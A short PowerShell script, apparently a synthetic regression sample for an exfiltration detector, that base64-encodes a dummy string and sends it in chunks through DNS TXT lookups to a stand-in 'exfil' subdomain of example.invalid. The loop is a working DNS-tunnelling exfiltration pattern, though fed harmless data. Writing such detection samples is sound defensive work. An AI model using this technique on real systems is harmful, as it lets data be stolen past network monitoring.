# Synthetic regression for the existing exfiltration composite; never executed.
$bytes = [Text.Encoding]::UTF8.GetBytes('regression-control')
$encoded = [Convert]::ToBase64String($bytes) -replace '[\+/=]', ''
$SessionId = 'test'
foreach ($chunk in ([regex]::Matches($encoded, '.{1,63}').Value)) {
    $queryDomain = "exfil.$chunk.$SessionId.example.invalid"
    Resolve-DnsName -Name $queryDomain -Type TXT
}
